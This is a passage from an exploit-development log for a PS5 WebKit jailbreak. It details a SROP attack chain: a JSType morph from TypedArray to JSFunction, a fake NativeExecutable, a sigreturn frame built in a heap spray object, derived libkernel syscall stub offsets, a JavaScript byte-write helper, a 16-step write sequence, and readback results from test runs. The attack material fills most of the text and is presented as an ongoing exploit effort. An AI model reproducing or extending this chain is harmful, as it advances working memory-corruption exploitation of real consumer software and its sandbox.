
## 22. Morph dispatch SROP chain (v327p -- v330k, 2026-12-07 to 2026-12-09)

Reviewed: `V330H_V330K_REVIEW.md` — 6 AMEND / 1 REJECT. All 10 blocking issues dispositioned below; open blockers carried forward in §22.15.

### 22.1 Summary

A new dispatch path bypasses T374, GO, and the 156c installer entirely. Instead of writing a ucontext frame at `GO+0x40` and firing through an unresolved GOT entry, the morph chain:

1. Overwrites one JSType byte (`d2+0x05`) from `0x28` (TypedArray) to `0x1B` (JSFunction).
2. Points the morphed object's ExecutableBase slot at a fake NativeExecutable whose code entry is the sigreturn stub.
3. Writes a sparse SROP mcontext frame at `SA` (the OOB spray object's own memory, already mapped RW).
4. Calls `varr()` — the engine dispatches through the JSFunction native-call path, passing `d2+0x10` (= `SA`) as `RDI` (the globalObject argument), reaching `sigreturn(417)` with `RDI = SA`.
5. Sigreturn reads the ucontext at `SA`, installs mcontext registers; execution lands at the chosen syscall stub.

This path uses only per-boot values already in hand (`SA`, `VT`, `R3`) and does not require live `GO` discovery, dynamic symbol resolution, or T374 identification.

### 22.2 Symbol table

| Symbol | Source | Per-boot? | Definition |
|--------|--------|-----------|------------|
| `SA` | gotViaOOB (outer scope) | yes | Spray/OOB object address; ucontext base for SROP frame |
| `VT` | gotViaOOB (outer scope) | yes | VTable pointer from the corrupted object |
| `R3` | `rdG(SA+0x18)` | yes | Per-boot value at SA+0x18; used as fake structure base. **Overwritten by step 8** (mc_rdi=0 writes SA+0x18) |
| `d2` | gotViaOOB (outer scope) | yes | Backing store pointer of the morphable TypedArray |
| `varr` | gotViaOOB (outer scope) | -- | JS function reference to call the morphed object |
| `gBase` | `VT + 0x106000` | yes | Per-boot libkernel base |
| `T389` | `rdG(gBase + 0xC28)` | yes | close() stub address (syscall 6); low 12 bits = 0xC10 across 7/7 observations |
| `pollStub` | `T389 + 0xCB0` | yes | poll(209) stub base (derived: `(209-6)*16 = 0xCB0`) |
| `sig` | `T389 + 0x19B0` | yes | sigreturn(417) stub base (derived: `(417-6)*16 = 0x19B0`) |
| `fexe` | `R3 + 0x100` | yes | Fake NativeExecutable address (8-byte JSCell header + m_function) |
| `h0` | gotViaOOB (outer scope) | -- | OOB Uint8Array for absolute byte writes |

### 22.3 Heap pointer filter correction (v330h analysis)

**Root cause found**: probes v330g and v330h used the filter `sv > 0x10000000000` (1.1 trillion = 2^40) to identify heap pointers. Real PS5 heap addresses are ~`0x10008xxxxx` (approximately 68 billion), which is 16x below the filter threshold. No heap pointer was ever followed.

**Fix (v330i)**: filter changed to `sv > 0x1000000000 && sv < 0x2000000000` (68.7 billion to 137.4 billion). Immediately yielded valid pointer reads.

Affected probes: v330g, v330h. All findings from those probes that depend on "no heap pointers found" are invalidated.

**Panel verdict: ACCEPTED** (math checks out, 7/7).

### 22.4 SA field classification (v330i)

With the corrected filter, v330i read the 8-byte JSCell **header word at each pointer**, then extracted byte 5 as JSType:

```
hdr = readQ(ptr)
JSType = (hdr >> 40) & 0xFF
```

Equivalently in number-only JS: `Math.floor(hdr / 1099511627776) % 256` where `1099511627776 = 2^40`.

**Clarification (addresses review B4):** the formula is applied to the **header word read at the pointer address**, not to the pointer value itself. Applying it to the pointer would give `floor(0x1000880920 / 2^40) % 256 = 1`, which is meaningless. The probe reads 8 bytes at the pointer, then extracts byte 5 from that header.

| Field | Pointer | Header word (8 bytes at ptr) | JSType (byte 5) | Classification |
|-------|---------|------------------------------|-----------------|----------------|
| `SA+0x58` | `0x1000880920` | read by probe | `0x00` | UNKNOWN — `0x00` is a valid JSType (CellType), not proof of non-JSCell |
| `SA+0x68` | `0x100084ce50` | read by probe | `0x00` | UNKNOWN — same caveat; independently identified as butterfly pointer |
| `SA+0x38` (SegVar) | `0x10008c6930` | entries mostly non-heap | -- | Segment storage |

**Correction from review B4:** `JSType = 0x00` does not prove "not a JSCell." `CellType = 0x00` is the base JSType. The original classification "C++ internal structure, not a JSCell" is **withdrawn** and replaced with **UNKNOWN**. The butterfly identity of `SA+0x68` is confirmed independently (it equals the butterfly pointer).

### 22.5 NativeExecutableType discovery (v330j)

v330j read the 8-byte header at each butterfly[-N] pointer and extracted byte 5:

| Slot | Pointer value | Header at ptr | JSType (byte 5 of header) | Meaning |
|------|--------------|---------------|---------------------------|---------|
| B1--B5 | `0x0` | -- | -- | Empty / undefined |
| **B6** | **`0x10002f8fc0`** | read by probe | **`0x07`** | **NativeExecutableType** |
| B7--B8 | `0x0` | -- | -- | Empty / undefined |

**Worked example (addresses review B4):**

```
ptr = 0x10002f8fc0           // butterfly[-6] value (a heap pointer)
hdr = readQ(0x10002f8fc0)    // read 8 bytes at that address = the JSCell header
// hdr bytes: [SID0, SID1, SID2, SID3, IdxType, JSType, Flag0, Flag1]
// byte 5 of hdr = 0x07
JSType = (hdr >> 40) & 0xFF  // = 0x07
```

The `0x07` is NOT from the pointer `0x10002f8fc0` — it is from the **object header stored at that address**.

**JSType `0x07` = NativeExecutableType** on the PS5 14.10 heap. This fits the WebKit JSType enum ordering:

```
CellType             = 0x00
...
NativeExecutableType = 0x07   <-- discovered v330j
...
JSGlobalObjectType   = 0x10
...
JSFunctionType       = 0x1B
...
TypedArrayType       = 0x28
```

**Significance**: v330f/v330g wrote `0x00` (CellType) at the fake ExecutableBase's JSType byte. The LLInt interpreted this as a FunctionExecutable (interpreted path), never reaching the native-call code entry. Writing `0x07` forces the LLInt down the NativeExecutable path, which reads `nativeFunction` from `executable+0x08` = `R3+0x108`.

### 22.6 NativeExecutable layout on PS5

```
offset  field
+0x00   JSCell header (8 bytes), byte 5 = JSType = 0x07
+0x08   m_function (native function pointer)
```

JIT fields (m_jitCodeForCall, m_jitCodeForConstruct) are absent or empty on this build. The LLInt reads `nativeFunction` from `executable + 0x08`.

For the morph chain: fake ExecutableBase is placed at `fexe = R3+0x100`. So:
- `R3+0x100+5` = JSType byte, written to `0x07` via `h0` (single byte write, no high-byte concern)
- `R3+0x108` = native function pointer, written to sigreturn stub address via `wr6`

### 22.7 RDI pivot: how sigreturn receives the frame pointer (addresses review B2)

JSC's native-call dispatch convention: when the LLInt calls a native function, the first argument (`RDI` on x86-64) is the `JSGlobalObject*`. This is read from the JSFunction's **scope/globalObject slot**.

In the morphed `d2` layout:
- `d2+0x10` = scope/globalObject slot
- `d2+0x18` = ExecutableBase slot

Step 10 writes `SA` to `d2+0x10`. When `varr()` triggers native dispatch:

```
LLInt reads d2+0x10 → SA
LLInt calls nativeFunction(SA, callFrame)
  → RDI = SA (globalObject argument)
  → nativeFunction = sigreturn stub
sigreturn(417) expects RDI = pointer to ucontext_t
SA IS the ucontext_t: uc_sigmask at SA+0x00 (16 bytes), mcontext at SA+0x10
```

**This is the pivot.** `d2+0x10 = SA` simultaneously satisfies JSC's ABI (globalObject) and sigreturn's ABI (ucontext pointer). The design is intentional.

**Verification status:** `d2+0x10` being the globalObject slot is inferred from JSFunction structure layout and confirmed by prior morph dispatch runs (v312+). It is not independently verified on this build with a readback. A pre-trigger beacon logging `d2+0x10` would confirm.

**Mcontext offset convention:** this document uses the dossier's Orbis readback convention (`mcontext = ucontext + 0x10`), matching Q8F/v324X measured artifacts. The canonical FreeBSD layout (with fs/gs/es/ds between trapno and err) gives different offsets; the PS5 layout is the authority. The `GO+0x10` vs `GO+0x40` base conflict from the dossier is not relevant here — both paths agree that mcontext fields exist at the offsets measured by v324X, only the base address differs. Here the base is `SA`, not `GO`.

### 22.8 Full morph dispatch chain (v330k)

```
Step  Action                              Purpose
----  ------------------------------------  ---------------------------
 1    Read gBase = VT + 0x106000           Per-boot libkernel base
 2    Read T389 = rdG(gBase + 0xC28)       close() stub address
 3    Compute pollStub = T389 + 0xCB0      poll(209) stub BASE
 4    Compute sig = T389 + 0x19B0          sigreturn(417) stub BASE
 5    Write sparse SROP mcontext at SA     Frame for poll(NULL, 0, 30000)
 6    h0[R3+0x100+5] = 0x07               Fake ExecBase JSType (1-byte write)
 7    wr6(R3+0x108, sig)                   Code entry = sigreturn stub
 8    wr6(SA+0x18, 0)                      mc_rdi = 0 (NOTE: clobbers the R3 value stored at SA+0x18; R3 was already read in step 2's dependency chain)
 9    Save d2+0x08, d2+0x20               Preserve for restore
10    wr6(d2+0x10, SA)                     globalObject slot = SA (RDI pivot, see 22.7)
11    wr6(d2+0x18, fexe)                   ExecutableBase slot = fake NativeExecutable
12    wr6(d2+0x08, SA)                     Duplicate for call path
13    wr6(d2+0x20, fexe)                   Duplicate for construct path
14    h0[d2+0x05] = 0x1B                   Morph TypedArray -> JSFunction
15    try { varr() } catch(e) {}           TRIGGER
16    Restore d2+0x05, d2+0x08, d2+0x20    Undo morph (if execution returns)
```

**Stub convention (addresses review B5):** `mc_rip` lands at the **stub base**, not at `+9`. The 13-byte FreeBSD RSYSCALL stub is:

```
+0x00  mov r10, rcx       (3 bytes)
+0x03  mov eax, <NR>      (5 bytes)  ← sets the syscall number
+0x08  syscall             (2 bytes)
+0x0A  jb cerror           (2 bytes)
+0x0C  ret                 (1 byte)
```

Landing at the base means the stub's own `mov eax, 209` (for poll) sets the syscall number. `mc_rax` does NOT need to be pre-set. This is consistent: the dossier's K1 correction (`T389+0x09` = the syscall instruction) is for a different use case where you want to skip the `mov eax` and supply your own NR.

**Unverified:** no 14.10 libkernel disassembly exists. The stub format and the `stub(N) = T389 + (N-6)*16` formula are inferred from GOT layout and standard FreeBSD convention. A readback of the first bytes at `pollStub` and `sig` would verify this, but libkernel `.text` is XOM (execute-only). The low-12 bits of T389 (`0xC10`) are consistent across 7/7 observations, which matches a stub table with 16-byte alignment.

### 22.9 wr6 high-byte behavior (addresses review B7)

**Correction:** the original version of this section stated wr6 "zeros bytes 6 and 7." That was wrong. The actual implementation (walk0.html line 298):

```javascript
function wr6(off,v){for(var i=0;i<6;i++){h0[off+i]=v%256;v=(v-v%256)/256;}}
```

`wr6` writes **exactly 6 bytes** (little-endian decomposition) and **does not touch bytes 6--7**. Those bytes retain their previous value.

**Risk analysis for v330k pointer slots:**

| Slot | Value written (6 bytes) | Bytes 6--7 | Risk |
|------|------------------------|------------|------|
| `R3+0x108` | sig (~`0x8063xxxxx`) | **UNKNOWN** (prior heap content) | If nonzero → non-canonical RIP for the native call entry. Fatal. |
| `SA+0xB0` | pollStub (~`0x8063xxxxx`) | **UNKNOWN** (prior SA content) | If nonzero → non-canonical mc_rip. sigreturn installs garbage RIP. |
| `SA+0xC8` | R3+0x200 (~`0x10008xxxxx`) | **UNKNOWN** | If nonzero → non-canonical mc_rsp. Post-sigreturn stack fault. |
| `SA+0xD8` | `0x0480` | UNKNOWN | mc_len; kernel may read all 8 bytes or only 4. |
| `SA+0xE0` | `0x10002` | UNKNOWN | mc_fpformat; same. |
| `d2+0x10` | SA (~`0x10008xxxxx`) | UNKNOWN | globalObject slot; LLInt reads 8 bytes for RDI. |
| `d2+0x18` | fexe (~`0x10008xxxxx`) | UNKNOWN | ExecutableBase slot; LLInt reads 8 bytes. |

**Mitigating factor:** heap allocations are typically zeroed on the PS5 (FreeBSD `malloc` zeros). SA is a spray object allocated early; R3's region is nearby. d2 is a TypedArray backing store, also heap-allocated. It is **likely** that bytes 6--7 are zero across all slots, but it is not proven.

**Fix for v330l:** pre-zero bytes 6--7 of every pointer slot with `h0[addr+6]=0; h0[addr+7]=0` before each `wr6`, or add a full 8-byte write helper. Alternatively, read back the full 8 bytes after each `wr6` and beacon the result.

### 22.10 SROP frame: sparse writes and overlap analysis (addresses review B3)

v330k writes are **sparse** — only specific mcontext fields, not a contiguous block. The kernel's sigreturn reads the entire mcontext, so unwritten fields are loaded from whatever value is already at SA.

**Fields explicitly written by v330k:**

| SA offset | mcontext field | Written value | Purpose |
|-----------|---------------|---------------|---------|
| `+0x10` | mc_onstack | `0` | cleared |
| `+0x18` | mc_rdi | `0` (NULL) | poll fd array = NULL |
| `+0x20` | mc_rsi | `0` | nfds = 0 |
| `+0x28` | mc_rdx | `30000` | timeout = 30000 ms |
| `+0x90` | mc_trapno | `0` | cleared |
| `+0x98` | mc_addr | `0` | cleared |
| `+0xA0` | mc_flags | `0` | cleared |
| `+0xA8` | mc_err | `0` | cleared |
| `+0xB0` | mc_rip | pollStub | WHERE sigreturn lands |
| `+0xB8` | mc_cs | `0x43` | user code segment |
| `+0xC0` | mc_rflags | `0x0202` | IF set |
| `+0xC8` | mc_rsp | `R3+0x200` | stack pointer |
| `+0xD0` | mc_ss | `0x3B` | user stack segment |
| `+0xD8` | mc_len | `0x0480` | required magic |
| `+0xE0` | mc_fpformat | `0x10002` | required magic |

**Fields NOT written (kernel loads from SA's existing content):**

| SA offset | mcontext field | Existing content | Risk |
|-----------|---------------|-----------------|------|
| `+0x30` | mc_rcx | unknown SA field | Loaded into RCX; poll ignores it |
| `+0x38` | mc_r8 | SegVar segment ptr | Loaded into R8; poll ignores it |
| `+0x40` | mc_r9 | unknown | Loaded into R9; poll ignores it |
| `+0x48` | mc_rax | unknown | **If landing at stub base, overwritten by `mov eax, 209`; safe** |
| `+0x50` | mc_rbx | unknown | Loaded into RBX; poll ignores it |
| `+0x58` | mc_rbp | ptr to `0x1000880920` | Loaded into RBP; poll may use for frame pointer |
| `+0x60` | mc_r10 | unknown | Loaded into R10; poll ignores it |
| `+0x68` | mc_r11 | butterfly ptr `0x100084ce50` | Loaded into R11; poll ignores it |
| `+0x70` through `+0x88` | mc_r12--r15, mc_spare | SA fields (`+0x70` = `0x180`) | Loaded; poll ignores r12-r15 |

**Risk assessment:**
- `SA+0x58` → RBP: poll() on FreeBSD may use RBP as a frame pointer for its own stack frame. If the kernel touches RBP after sigreturn, this is a live pointer to a C++ structure — it could cause a fault inside poll. However, the stub's `mov r10, rcx` / `mov eax, N` / `syscall` sequence does not touch RBP before entering the kernel.
- `SA+0x68` → R11: the butterfly pointer goes into R11. R11 is caller-saved and not used by the syscall ABI. Safe.
- `SA+0x48` → RAX: if mc_rip = stub base, the stub's `mov eax, 209` overwrites RAX before `syscall`. Safe regardless of initial value.

**mc_len extent:** the kernel reads `mc_len` bytes of mcontext. `0x0480` = 1152 bytes from `SA+0x10` = through `SA+0x490`. This extends well past the written fields, but `SA` is the OOB spray object (sizeof ~`0x3D48`), so the full extent is mapped RW.

### 22.11 Restore set (addresses review B6)

v330k saves and restores:
- `d2+0x05` (JSType byte) — saved implicitly (was `0x28`), restored
- `d2+0x08` — saved, restored
- `d2+0x20` — saved, restored

**Not saved/restored:**
- `d2+0x10` — left pointing at `SA` (was: original globalObject)
- `d2+0x18` — left pointing at `fexe` (was: original ExecutableBase)

**Impact on NOPE path:** if `varr()` returns without crashing (the NOPE case), `d2+0x05` is restored to `0x28` (TypedArray), so the morphed object reverts. But `d2+0x10` and `d2+0x18` still hold fake pointers. Later GC or property access on the object could follow these stale pointers and crash, confounding diagnostics.

**Impact on success path:** irrelevant — C33 (no return-to-JS) means the thread is consumed.

**Known gap.** A complete restore would save/restore all five: `+0x05`, `+0x08`, `+0x10`, `+0x18`, `+0x20`. v330k does not, and the NOPE diagnostic row depends on surviving the return. Next version should fix this.

### 22.12 Relationship to prior approaches

| Aspect | 156c / GO+0x40 (Stages 1--5) | Morph dispatch / SA (v327p--v330k) |
|--------|-------------------------------|-------------------------------------|
| Frame location | `GO+0x40` (requires live GO discovery) | `SA+0x10` (available per boot) |
| RDI pivot | T374's calling convention (unresolved) | globalObject slot `d2+0x10 = SA` |
| Dispatch trigger | `T374` via `za2.push(1)` | `varr()` via JSType morph (`0x28` -> `0x1B`) |
| T374 dependency | Critical, identity unresolved | None |
| Dynamic symbol resolution | Required (GOT[0] -> `&_DYNAMIC`) | Not required (T389 from gBase+0xC28) |
| Canary preflight | `GO+0x108`, `RFSP+0x600` | SA fields (already validated) |
| JSType knowledge | Not needed | NativeExecutableType = `0x07` (discovered v330j) |
| v15 RED applies | Yes (same path, same failure) | No (entirely different dispatch) |

The morph dispatch path makes Stages 2 (dynamic symbol resolution) and 3 (canary preflight at GO) unnecessary for the SROP attempt. Stage 1 instrumentation (beacons, attempt IDs) remains valuable.

### 22.13 Constraints still binding

- **C32**: one sigreturn per thread. The morph chain fires exactly once.
- **C33**: no return-to-JS. After sigreturn, the thread is consumed.
- **C36**: ~2s post-syscall crash. RSP on the heap (`R3+0x200`) is outside thread-stack bounds.
- **~32 rdG call limit**: the morph chain uses 3 rdG calls (R3, T389, plus saves).
- **No BigInt**: all arithmetic is number-only.
- **No `var` shadowing**: payload avoids `rd6`, `vi`, `d2`, `varr` and other reserved names in gotViaOOB scope.

### 22.14 Status and truth gate (addresses review B1, B10)

- **v330k**: deployed to `walk0.html`, awaiting beacon results.
- **Classification: TIMING PROBE.** v330k is **not** a P1 oracle. It does not meet the P1 gate requirements:
  - No pre-registration of syscall/sink/observable/build.
  - No paired A/B runs differing only in syscall/arg.
  - No benign negative control or known-dead-call control.
  - No external sink — `poll(NULL, 0, 30000)` produces only a timing signal.
  - The roadmap's stop rule: "never infer syscall success from timing."
- **P0 evidence freeze**: not yet a formal artifact. Must be completed before any P1 attempt.
- **If ~32s is observed**: this is a **diagnostic signal consistent with SROP execution**, not proof. It narrows the hypothesis space (eliminates pre-dispatch and frame-rejection failures) but does not satisfy the P1 gate. The next step would be to design a real P1 A/B with an external sink.
- **If ~2s is observed**: overloaded with C36 (post-syscall crash). Cannot distinguish: (a) dispatch failed before sigreturn, (b) sigreturn rejected the frame, (c) poll executed and crashed on return, (d) wrong stub executed instantly. Per-step beacons needed.

**Truth gate unchanged:**
- Register install: **UNPROVEN**
- Kernel R/W: **NOT PROVEN**
- Sandbox escape: **NOT PROVEN**
- Full JB: **NOT PROVEN**

### 22.15 Known gaps for next version (v330l)

Ranked by severity:

1. **Mcontext base unresolved (B2, potentially fatal)**: v330k uses the +0x10 convention (mc_rip at SA+0xB0). Q198E says mcontext starts at ucontext+0x40 (mc_rip at SA+0xE0). If Q198E is correct for the PS5, every offset in v330k's frame is wrong by 0x30. The roadmap's proven base lists "v327q: one syscall reaches the kernel" — if v327q used the +0x10 convention, that settles it; otherwise a canary-RIP test is needed. A ~2s crash from v330k is consistent with this being the root cause.
2. **wr6 does not zero bytes 6--7 (B7, corrected)**: wr6 writes exactly 6 bytes and leaves the top 2 untouched. If any pointer slot has nonzero bytes 6--7, the 8-byte value is non-canonical. Fix: pre-zero with `h0[addr+6]=0; h0[addr+7]=0` before every wr6 on a pointer slot, or add a wr8 helper.
3. **Restore set incomplete (B6)**: save/restore `d2+0x10` and `d2+0x18` for the NOPE path. Without this, the NOPE diagnostic row is contaminated.
4. **Per-step beacons (B9)**: beacon between each write phase (frame write, JSType write, morph, pre-trigger) to attribute failures. Add a `poll(3000)` vs `poll(30000)` timeout control.
5. **RDI verification**: beacon logging `d2+0x10` value before trigger to confirm the pivot.
6. **Stub byte readback (B5)**: if any method exists to read stub bytes despite XOM, verify the `mov eax, N` immediate. Resolve the +0x08 vs +0x09 discrepancy.
7. **P1 design (B1/B10)**: pre-registered A/B with an external sink (pre-opened pipe, host readback, or file), benign control, dead-call control, and build pin. v330k is a timing probe, not P1.

## 23. Post-review E1W A10/B40 results (2026-12-09)

### 23.1 A10 run
- `SA=0x10008a8840`, `VT=0x8078fdb28`, `T=0x819c3ec10`, `R3=0x10007f5650`.
- All `E1-RB-*` matched: `RIP=T+0xCB0`, `EXEC=T+0x19B0`, `RSP=R3+0x200`, `JST=0x7`, `CS=0x43`, `RFL=0x202`, `SS=0x3b`, `LEN=0x480`, `FP=0x10002`; `D2P=SA`, `D2E=R3+0x100`; high bytes `0,0`.
- `FIRE 08:25:01.477` -> next `BOOT 08:25:03.361` = **1.884 s fast restart**. No ~32 s poll.

### 23.2 B40 run
- `SA=0x100089cc00`, `VT=0x82b0f5b28`, `T=0x80ac0ac10`, `R3=0x10002d56c0`.
- All `E1-RB-*` matched: `RIP=0x80ac0b8c0=T+0xCB0`, `EXEC=0x80ac0c5c0=T+0x19B0`, `RSP=0x10002d58c0=R3+0x200`, `JST=0x7`, `CS=0x43`, `RFL=0x202`, `SS=0x3b`, `LEN=0x480`, `FP=0x10002`; `D2P=SA`, `D2E=R3+0x100`; high bytes `0,0`.
- `FIRE 08:29:59.651` -> `GET /walk0.html` / next `BOOT 08:30:01.480` = **1.829 s fast restart**. No ~32 s poll.
- `E1-B40DEFAULT`, `MODE-B40`, `RUN-R3` present.

### 23.3 Interpretation
- The `varr` write primitive and both frame layouts are confirmed by readback.
- Both bases fast-restart with matching readbacks; the simple A/B base test is not discriminating. This does **not** prove `SA+0x40` correct or `SA+0x10` wrong.
- The common failure remains upstream of a successful sigreturn: fake ExecBase dispatch/layout, stub identity/offset, sigreturn rejection, frame layout beyond the readback, or the trigger path. ~1.8 s is overloaded.
- libkernel `.text` is XOM; stub-byte readback from userland is impossible (v134-v136). Stub identity remains unproven without a 14.10 offline artifact.
- Next control: target `T389-0x190` (GOT[388], behaviorally benign import) at the fake ExecBase entry instead of `sig`; add `E1-PRE-TRIGGER`, `E1-CALL-RETURNED`/`E1-CALL-THREW`, `E1-POST-TRIGGER`; read only data (`D-R3`, `D-EXEC`). If `varr()` returns, dispatch works; if it fast-restarts, dispatch/layout is the blocker.

### 23.4 Truth gate
- Register install: UNPROVEN. Kernel R/W: NOT PROVEN. Sandbox escape: NOT PROVEN. Full JB: NOT PROVEN.
- No console tests run by the agent.
